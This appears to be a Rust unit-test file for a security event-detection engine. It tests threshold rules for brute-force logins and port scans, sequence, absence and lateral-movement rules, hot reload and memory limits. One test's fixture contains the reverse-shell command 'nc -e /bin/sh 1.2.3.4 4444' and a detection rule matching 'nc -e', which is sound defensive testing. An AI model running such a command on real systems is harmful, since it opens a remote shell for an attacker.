use super::*;
use crate::rule::{test_epoch, validate};
use ilios_core::{AuthInfo, EventCategory, NetworkInfo, OsFamily, ProcessInfo, ServiceInfo};

fn rule(src: &str) -> Rule {
    validate(src).unwrap_or_else(|e| panic!("{e:?}"))
}

fn engine(rules: Vec<Rule>) -> Engine {
    let mut e = Engine::new(EngineConfig { behavior: None, ..Default::default() });
    let errs = e.set_rules(rules);
    assert!(errs.is_empty(), "{errs:?}");
    e
}

fn at(s: i64) -> DateTime<Utc> {
    test_epoch() + Duration::seconds(s)
}

fn auth(action: &str, user: &str, ip: &str, ts: i64) -> Event {
    let mut e = Event::new("t", EventCategory::Authentication, action).at(at(ts)).auth(AuthInfo {
        user: Some(user.into()),
        src_ip: Some(ip.into()),
        service: Some("sshd".into()),
        ..Default::default()
    });
    e.host = "h1".into();
    e.os = OsFamily::Linux;
    e.id = Uuid::from_u128((ts + 1_000_000) as u128 * 1000 + user.len() as u128 * 10 + action.len() as u128);
    e
}

const BRUTE: &str = r#"
id: brute
name: Brute
severity: high
category: credential_access
title: "{{count}} failures from {{auth.src_ip}} ({{group}})"
detect:
  threshold:
    where: {category: authentication, action: login_failed}
    group_by: [auth.src_ip]
    count: 10
    window: 5m
"#;

fn run(e: &mut Engine, evs: &[Event]) -> Vec<Detection> {
    evs.iter().flat_map(|x| e.process(x)).collect()
}

#[test]
fn match_rule_with_os_filter_and_index() {
    let r = rule(
        r#"
id: m1
name: M
severity: medium
category: execution
os: linux
title: "{{process.name}} on {{host}}"
group_by: [process.user]
detect:
  match:
    category: process
    action: process_start
    process.cmdline|contains: "nc -e"
"#,
    );
    let mut e = engine(vec![r]);
    let mut ev = Event::new("t", EventCategory::Process, "process_start").at(at(0)).process(ProcessInfo {
        name: Some("nc".into()),
        cmdline: Some("nc -e /bin/sh 1.2.3.4 4444".into()),
        user: Some("www-data".into()),
        ..Default::default()
    });
    ev.os = OsFamily::Linux;
    ev.host = "h".into();
    let d = e.process(&ev);
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].title, "nc on h");
    assert_eq!(d[0].context["matched"]["process.cmdline"], "nc -e /bin/sh 1.2.3.4 4444");
    assert_eq!(d[0].context["group_by"]["process.user"], "www-data");
    // Same input -> same id and group key (determinism).
    let d2 = e.process(&ev);
    assert_eq!(d[0].id, d2[0].id);
    assert_eq!(d[0].group_key, d2[0].group_key);
    // Other OS: not evaluated.
    let mut w = ev.clone();
    w.os = OsFamily::Windows;
    assert!(e.process(&w).is_empty());
    // Other category: not even evaluated thanks to the index.
    let evals = e.stats().rule_evaluations;
    let other = Event::new("t", EventCategory::File, "file_create").at(at(1));
    assert!(e.process(&other).is_empty());
    assert_eq!(e.stats().rule_evaluations, evals);
    // Different group_by value -> different group key.
    let mut u = ev.clone();
    u.process.as_mut().unwrap().user = Some("root".into());
    assert_ne!(e.process(&u)[0].group_key, d[0].group_key);
}

#[test]
fn threshold_fires_once_then_extends_by_doubling() {
    let mut e = engine(vec![rule(BRUTE)]);
    let evs: Vec<Event> = (0..200).map(|i| auth("login_failed", "root", "203.0.113.5", i)).collect();
    let d = run(&mut e, &evs);
    // Fire at 10, extend at 20, 40, 80, 160.
    let counts: Vec<u64> = d.iter().map(|x| x.context["count"].as_u64().unwrap()).collect();
    assert_eq!(counts, vec![10, 20, 40, 80, 160]);
    assert_eq!(d[0].title, "10 failures from 203.0.113.5 (auth.src_ip=203.0.113.5)");
    assert!(d.iter().all(|x| x.group_key == d[0].group_key));
    assert_eq!(d[0].context["extension"], false);
    assert_eq!(d[1].context["extension"], true);
    assert_eq!(d[0].event_ids.len(), 10);
    assert_eq!(*d[0].event_ids.last().unwrap(), evs[9].id);
    // Extension carries the events since the previous detection.
    assert_eq!(d[1].event_ids.len(), 10);
    assert!(e.stats().folded_hits > 0);
}

#[test]
fn threshold_window_cooldown_and_separate_groups() {
    let mut e = engine(vec![rule(BRUTE)]);
    // 9 failures, then a 6-minute pause, then 9 more: never 10 within 5 min.
    let mut evs: Vec<Event> = (0..9).map(|i| auth("login_failed", "u", "10.0.0.1", i)).collect();
    evs.extend((0..9).map(|i| auth("login_failed", "u", "10.0.0.1", 400 + i)));
    // Another source with 10 failures fires on its own.
    evs.extend((0..10).map(|i| auth("login_failed", "u", "10.0.0.2", 500 + i)));
    let d = run(&mut e, &evs);
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].context["group_values"]["auth.src_ip"], "10.0.0.2");
    // After the cooldown (= window) a new burst fires again.
    let more: Vec<Event> = (0..10).map(|i| auth("login_failed", "u", "10.0.0.2", 2000 + i)).collect();
    let d2 = run(&mut e, &more);
    assert_eq!(d2.len(), 1);
    assert_eq!(d2[0].group_key, d[0].group_key);
    assert_ne!(d2[0].id, d[0].id);
}

#[test]
fn threshold_out_of_order_and_late_events() {
    let mut e = engine(vec![rule(BRUTE)]);
    // Newest first, then older ones within the window: still counted.
    let mut evs = vec![auth("login_failed", "u", "10.9.9.9", 100)];
    evs.extend((0..9).map(|i| auth("login_failed", "u", "10.9.9.9", 50 + i)));
    assert_eq!(run(&mut e, &evs).len(), 1);
    // An event far older than the window is dropped.
    let late = auth("login_failed", "u", "10.9.9.9", -1000);
    assert!(e.process(&late).is_empty());
    assert_eq!(e.stats().late_events_dropped, 1);
}

#[test]
fn threshold_distinct_port_scan() {
    let r = rule(
        r#"
id: scan
name: Scan
severity: medium
category: discovery
title: "scan from {{network.src_ip}}: {{distinct_count}} ports"
detect:
  threshold:
    where: {category: network, action: connection_open}
    group_by: [network.src_ip]
    distinct: network.dst_port
    count: 20
    window: 1m
"#,
    );
    let mut e = engine(vec![r]);
    let conn = |port: u16, s: i64| {
        let mut ev = Event::new("t", EventCategory::Network, "connection_open").at(at(s)).network(NetworkInfo {
            src_ip: Some("198.51.100.7".into()),
            dst_port: Some(port),
            ..Default::default()
        });
        ev.host = "h".into();
        ev.id = Uuid::from_u128(u128::from(port) + (s as u128) * 100_000);
        ev
    };
    // 100 connections to the same port: no scan.
    let same: Vec<Event> = (0..100).map(|i| conn(443, i / 4)).collect();
    assert!(run(&mut e, &same).is_empty());
    // 25 distinct ports: one detection at 20.
    let scan: Vec<Event> = (0..25).map(|i| conn(1000 + i as u16, 30 + i / 5)).collect();
    let d = run(&mut e, &scan);
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].title, "scan from 198.51.100.7: 20 ports");
    assert_eq!(d[0].context["distinct_field"], "network.dst_port");
}

const SEQ: &str = r#"
id: seq
name: Seq
severity: high
category: credential_access
title: "success for {{auth.user}} after failures ({{count}} events)"
detect:
  sequence:
    window: 10m
    by: [auth.user, auth.src_ip]
    steps:
      - name: failures
        where: {category: authentication, action: login_failed}
        count: 5
      - name: success
        where: {category: authentication, action: login_success}
"#;

#[test]
fn sequence_failures_then_success() {
    let mut e = engine(vec![rule(SEQ)]);
    let mut evs: Vec<Event> = (0..6).map(|i| auth("login_failed", "bob", "10.1.1.1", i)).collect();
    evs.push(auth("login_success", "bob", "10.1.1.1", 10));
    let d = run(&mut e, &evs);
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].title, "success for bob after failures (7 events)");
    assert_eq!(d[0].event_ids.len(), 7);
    assert_eq!(d[0].context["step_detail"][0]["matched"], 6);
    // Cooldown: an immediate repeat for the same key is folded.
    let mut again: Vec<Event> = (0..5).map(|i| auth("login_failed", "bob", "10.1.1.1", 20 + i)).collect();
    again.push(auth("login_success", "bob", "10.1.1.1", 30));
    assert!(run(&mut e, &again).is_empty());
}

#[test]
fn sequence_negative_cases() {
    let mut e = engine(vec![rule(SEQ)]);
    // Only 4 failures.
    let mut evs: Vec<Event> = (0..4).map(|i| auth("login_failed", "a", "10.1.1.1", i)).collect();
    evs.push(auth("login_success", "a", "10.1.1.1", 10));
    // Success from another IP.
    evs.extend((0..5).map(|i| auth("login_failed", "b", "10.1.1.1", 100 + i)));
    evs.push(auth("login_success", "b", "10.9.9.9", 110));
    // Success before the failures.
    evs.push(auth("login_success", "c", "10.1.1.1", 200));
    evs.extend((0..5).map(|i| auth("login_failed", "c", "10.1.1.1", 201 + i)));
    // Failures, then success after the window.
    evs.extend((0..5).map(|i| auth("login_failed", "d", "10.1.1.1", 300 + i)));
    evs.push(auth("login_success", "d", "10.1.1.1", 300 + 3600));
    assert!(run(&mut e, &evs).is_empty());
    // An out-of-order success older than the completed failure step does not count.
    let mut evs: Vec<Event> = (0..5).map(|i| auth("login_failed", "e", "10.1.1.1", 5000 + i)).collect();
    evs.push(auth("login_success", "e", "10.1.1.1", 4990));
    assert!(run(&mut e, &evs).is_empty());
}

#[test]
fn sequence_with_step_specific_keys() {
    let r = rule(
        r#"
id: svc-then-net
name: svc
severity: high
category: persistence
title: "service binary {{process.exe}} connected out"
detect:
  sequence:
    window: 1h
    by: [service.exe]
    steps:
      - where: {category: service, action: service_install}
      - where: {category: network, action: connection_open}
        by: [process.exe]
"#,
    );
    let mut e = engine(vec![r]);
    let mut inst = Event::new("t", EventCategory::Service, "service_install").at(at(0)).service(ServiceInfo {
        name: "x".into(),
        exe: Some(r"C:\Temp\x.exe".into()),
        ..Default::default()
    });
    inst.host = "w".into();
    let mut conn = Event::new("t", EventCategory::Network, "connection_open")
        .at(at(60))
        .process(ProcessInfo { exe: Some(r"C:\Temp\x.exe".into()), ..Default::default() });
    conn.host = "w".into();
    let mut other = conn.clone();
    other.process.as_mut().unwrap().exe = Some(r"C:\Windows\svchost.exe".into());
    assert!(e.process(&inst).is_empty());
    assert!(e.process(&other).is_empty());
    assert_eq!(e.process(&conn).len(), 1);
}

#[test]
fn sequence_across_hosts() {
    let r = rule(
        r#"
id: lateral
name: lateral
severity: high
category: lateral_movement
title: "{{auth.user}} spread"
detect:
  sequence:
    window: 1h
    by: [auth.user]
    across_hosts: true
    steps:
      - where: {action: login_success, host: h1}
      - where: {action: login_success, host: h2}
"#,
    );
    let mut e = engine(vec![r]);
    let a = auth("login_success", "eve", "10.0.0.1", 0);
    let mut b = auth("login_success", "eve", "10.0.0.1", 10);
    b.host = "h2".into();
    assert!(e.process(&a).is_empty());
    let d = e.process(&b);
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].host, "h2");
}

const ABSENT: &str = r#"
id: backup-missing
name: backup
severity: medium
category: availability
title: "backup {{fields.job}} did not finish within {{within}}"
detect:
  absence:
    trigger: {category: application, action: backup_start}
    expected: {category: application, action: backup_done}
    within: 1h
    by: [fields.job]
"#;

fn app(action: &str, job: &str, s: i64) -> Event {
    let mut e = Event::new("t", EventCategory::Application, action).at(at(s)).field("job", job);
    e.host = "db".into();
    e
}

#[test]
fn absence_via_tick_and_watermark() {
    let mut e = engine(vec![rule(ABSENT)]);
    assert!(e.process(&app("backup_start", "nightly", 0)).is_empty());
    assert!(e.process(&app("backup_start", "weekly", 10)).is_empty());
    assert!(e.process(&app("backup_done", "weekly", 1000)).is_empty());
    assert_eq!(e.stats().absence_pending, 1);
    // Not yet due (deadline + tolerance).
    assert!(e.tick(at(3600 + 100)).is_empty());
    let d = e.tick(at(3600 + 400));
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].title, "backup nightly did not finish within 1h");
    assert_eq!(d[0].ts, at(3600));
    assert_eq!(e.stats().absence_pending, 0);
    // Watermark-driven: a later unrelated event flushes the deadline.
    assert!(e.process(&app("backup_start", "x", 10_000)).is_empty());
    let d = e.process(&app("other", "y", 10_000 + 3600 + 301));
    assert_eq!(d.len(), 1);
}

#[test]
fn a_late_backlog_raises_no_absence_and_a_silent_host_does() {
    let on = |host: &str, action: &str, s: i64| Event { host: host.into(), ..app(action, "nightly", s) };
    let mut e = engine(vec![rule(ABSENT)]);
    // The server was away for 10 hours. `db` delivers what it kept, in two
    // batches; another host is up to date already.
    let now = 36_000;
    e.arriving(at(now));
    assert!(e.process(&on("web", "other", now)).is_empty());
    assert!(e.process(&on("db", "backup_start", 0)).is_empty());
    assert!(e.process(&on("web", "other", now + 5)).is_empty(), "the time of another host says nothing about this one");
    assert!(e.tick(at(now + 30)).is_empty(), "the rest is on its way");
    e.arriving(at(now + 40));
    assert!(e.process(&on("db", "backup_done", 180)).is_empty());
    assert!(e.tick(at(now + 4000)).is_empty());

    // really absent: the host's own later events show it ...
    assert!(e.process(&on("db", "backup_start", 200)).is_empty());
    assert_eq!(e.process(&on("db", "other", 200 + 3600 + 301)).len(), 1);
    // ... or it is not heard of any more
    let now = now + 5000;
    e.arriving(at(now));
    assert!(e.process(&on("db", "backup_start", 5000)).is_empty());
    assert!(e.tick(at(now + 299)).is_empty());
    assert_eq!(e.tick(at(now + 300)).len(), 1);
    // after a pause of the server everybody gets the time to report again
    assert!(e.process(&on("db", "backup_start", now)).is_empty());
    e.resumed(at(now + 90_000));
    assert!(e.tick(at(now + 90_000)).is_empty());
    assert_eq!(e.tick(at(now + 90_300)).len(), 1);
    assert_eq!(e.stats().absence_pending, 0);
}

#[test]
fn hot_reload_keeps_state_of_unchanged_rules_only() {
    let mut e = engine(vec![rule(BRUTE), rule(SEQ)]);
    let evs: Vec<Event> = (0..9).map(|i| auth("login_failed", "z", "10.5.5.5", i)).collect();
    assert!(run(&mut e, &evs).is_empty());
    // Reload with the same brute rule (title changed: state kept) and a changed sequence rule.
    let brute2 = rule(&BRUTE.replace("failures from", "failed logins from"));
    let seq2 = rule(&SEQ.replace("count: 5", "count: 3"));
    assert!(e.set_rules(vec![seq2, brute2]).is_empty());
    let d = e.process(&auth("login_failed", "z", "10.5.5.5", 9));
    assert_eq!(d.len(), 1, "threshold state survived the reload");
    assert!(d[0].title.starts_with("10 failed logins"));
    // Changed logic resets state.
    let brute3 = rule(&BRUTE.replace("count: 10", "count: 11"));
    e.set_rules(vec![brute3]);
    assert_eq!(e.stats().threshold_groups, 0);
    assert_eq!(e.rule_ids(), vec!["brute"]);
}

#[test]
fn set_rules_reports_errors_duplicates_and_skips_disabled() {
    let mut e = Engine::new(EngineConfig { behavior: None, ..Default::default() });
    let mut bad = rule(BRUTE);
    bad.id = "bad".into();
    if let Detect::Threshold(t) = &mut bad.detect {
        t.group_by = vec!["nope.field".into()];
    }
    let mut disabled = rule(SEQ);
    disabled.enabled = false;
    let errs = e.set_rules(vec![rule(BRUTE), rule(BRUTE), bad, disabled]);
    assert_eq!(errs.len(), 2);
    assert_eq!(e.rule_ids(), vec!["brute"]);
    assert_eq!(e.stats().rules_rejected, 2);
}

#[test]
fn lru_eviction_bounds_memory() {
    let mut cfg = EngineConfig { behavior: None, ..Default::default() };
    cfg.limits.max_groups_per_rule = 100;
    let mut e = Engine::new(cfg);
    e.set_rules(vec![rule(BRUTE)]);
    for i in 0..1000 {
        e.process(&auth("login_failed", "u", &format!("10.0.{}.{}", i / 250, i % 250), i));
    }
    let s = e.stats();
    assert!(s.threshold_groups <= 100, "{s:?}");
    assert!(s.groups_evicted_lru >= 900);
    // Time-based expiry via tick.
    e.tick(at(100_000));
    assert_eq!(e.stats().threshold_groups, 0);
    assert!(e.stats().groups_expired > 0);
}

#[test]
fn output_is_ordered_by_rule_id_then_ti() {
    let a = rule(&BRUTE.replace("id: brute", "id: zz-match").replace(
        "  threshold:\n    where: {category: authentication, action: login_failed}\n    group_by: [auth.src_ip]\n    count: 10\n    window: 5m\n",
        "  match: {action: login_failed}\n",
    ));
    let b = rule(&BRUTE.replace("id: brute", "id: aa-match").replace(
        "  threshold:\n    where: {category: authentication, action: login_failed}\n    group_by: [auth.src_ip]\n    count: 10\n    window: 5m\n",
        "  match: {auth.src_ip|cidr: 10.0.0.0/8}\n",
    ));
    let mut e = engine(vec![a, b]);
    let (ti, _) = crate::ti::ThreatIntel::new(vec![crate::ti::Indicator::new(crate::ti::IndicatorKind::Ip, "10.1.1.1")]);
    e.set_threat_intel(ti);
    let d = e.process(&auth("login_failed", "u", "10.1.1.1", 0));
    let ids: Vec<&str> = d.iter().map(|x| x.rule_id.as_str()).collect();
    assert_eq!(ids, vec!["aa-match", "zz-match", "threat-intel.ip"]);
    assert_eq!(e.stats().detections_threat_intel, 1);
}

#[test]
fn process_batch_sorts_by_time() {
    let mut e = engine(vec![rule(SEQ)]);
    let mut evs: Vec<Event> = (0..5).map(|i| auth("login_failed", "k", "10.1.1.1", i)).collect();
    evs.insert(0, auth("login_success", "k", "10.1.1.1", 10));
    assert_eq!(e.process_batch(&evs).len(), 1);
}

#[test]
fn a_threshold_above_the_group_capacity_can_be_reached() {
    // more events than `max_events_per_group` (2000) keeps by default
    let src = BRUTE.replace("count: 10", "count: 3000").replace("window: 5m", "window: 1h");
    let mut e = engine(vec![rule(&src)]);
    let evs: Vec<Event> = (0..3000).map(|i| auth("login_failed", "root", "203.0.113.5", i)).collect();
    let d = run(&mut e, &evs);
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].context["count"], 3000);
    // and what the parser accepts is what can work
    assert!(validate(&BRUTE.replace("count: 10", "count: 100000")).is_ok());
    assert!(validate(&BRUTE.replace("count: 10", "count: 100001")).is_err());
}

#[test]
fn windows_of_old_events_survive_the_clock() {
    // events of yesterday, evaluated now (after an outage), with ticks in between
    let now = at(86_400);
    let mut e = engine(vec![rule(BRUTE)]);
    e.tick(now);
    let evs: Vec<Event> = (0..10).map(|i| auth("login_failed", "root", "203.0.113.5", i)).collect();
    assert!(run(&mut e, &evs[..6]).is_empty());
    e.tick(now + Duration::seconds(30));
    assert_eq!(run(&mut e, &evs[6..]).len(), 1);
    // the state still goes away by itself
    e.tick(now + Duration::hours(3));
    assert_eq!(e.stats().groups_expired, 1);
}

#[test]
fn reset_state_drops_windows_and_keeps_rules() {
    let mut e = engine(vec![rule(BRUTE)]);
    let evs: Vec<Event> = (0..19).map(|i| auth("login_failed", "root", "203.0.113.5", i)).collect();
    assert!(run(&mut e, &evs[..9]).is_empty());
    e.reset_state();
    assert_eq!(run(&mut e, &evs[9..]).len(), 1, "ten new events are needed, and the rule is still there");
}

/// 10,000 attempts and then one a minute: the count never doubles again.
#[test]
fn an_attack_that_goes_on_is_reported_again() {
    let mut e = engine(vec![rule(BRUTE)]);
    let mut evs: Vec<Event> = (0..10_000).map(|i| auth("login_failed", "u", "203.0.113.5", i / 100)).collect();
    run(&mut e, &evs);
    evs = (1..=720).map(|n| auth("login_failed", "u", "203.0.113.5", 100 + n * 15)).collect();
    assert_eq!(run(&mut e, &evs).len(), 3, "once an hour");
    // what is below the threshold is not worth a new report
    evs = (1..=180).map(|m| auth("login_failed", "u", "203.0.113.5", 10_900 + m * 60)).collect();
    assert_eq!(run(&mut e, &evs).len(), 0);
}

#[test]
fn many_hosts_with_one_window_each_take_turns() {
    let mut cfg = EngineConfig { behavior: None, ..Default::default() };
    cfg.limits.max_groups_per_rule = 100;
    let mut e = Engine::new(cfg);
    e.set_rules(vec![rule(BRUTE)]);
    let from = |host: String, at| {
        let mut ev = auth("login_failed", "u", "203.0.113.5", at);
        ev.host = host;
        ev
    };
    for i in 0..150 {
        e.process(&from(format!("a{i:03}"), 1));
    }
    let evs: Vec<Event> = (0..10).map(|i| from("zz".into(), 2 + i)).collect();
    let mut found = 0;
    for (i, ev) in evs.iter().enumerate() {
        found += e.process(ev).len();
        e.process(&from(format!("b{i:03}"), 2));
    }
    assert_eq!(found, 1, "the newest window is not the one that goes");
}

#[test]
fn one_host_cannot_push_out_the_windows_of_others() {
    let mut cfg = EngineConfig { behavior: None, ..Default::default() };
    cfg.limits.max_groups_per_rule = 100;
    let mut e = Engine::new(cfg);
    e.set_rules(vec![rule(BRUTE)]);
    run(&mut e, &(0..9).map(|i| auth("login_failed", "u", "203.0.113.5", i)).collect::<Vec<_>>());
    let long = "x".repeat(100_000);
    for i in 0..500 {
        let mut ev = auth("login_failed", "u", &format!("{long}{i}"), 10);
        ev.host = "evil".into();
        e.process(&ev);
    }
    assert!(e.stats().threshold_groups <= 100 && e.stats().groups_evicted_lru >= 400);
    assert_eq!(run(&mut e, &[auth("login_failed", "u", "203.0.113.5", 11)]).len(), 1);
}
